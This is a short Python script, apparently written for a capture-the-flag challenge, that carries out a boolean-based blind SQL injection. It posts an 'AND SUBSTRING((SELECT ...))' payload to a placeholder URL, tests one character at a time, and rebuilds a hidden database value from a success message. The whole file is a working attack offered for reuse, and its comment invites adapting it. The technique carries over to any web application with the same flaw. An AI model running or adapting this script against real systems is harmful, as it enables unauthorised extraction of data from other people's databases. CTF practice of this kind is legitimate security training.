#!/usr/bin/python3
import requests
import string
import atexit

# This only works in a very specific CTF scenario. The current code assumes also that the "flag" ends with a }, but you can change the request to adapt it to your needs.

def on_exit():
  print(f"\n[+] Extracted Flag: {flag} recovered in {count} requests")
  print("Exiting...")

atexit.register(on_exit)

url = "https://my-url.com"
flag = ""
count = 0
for i in range(1,100):
  for c in string.printable:
    count += 1
    payload = f"1' AND SUBSTRING((SELECT information FROM info LIMIT 1),{i},1)='{c}' -- "
    response = requests.post(url, params={"id" : payload})
    if "Yes, We found it !!" in response.text:
        flag += c
        print("Found character:", c, "flag:", flag)
        if c == "}":
            exit(0)
        break
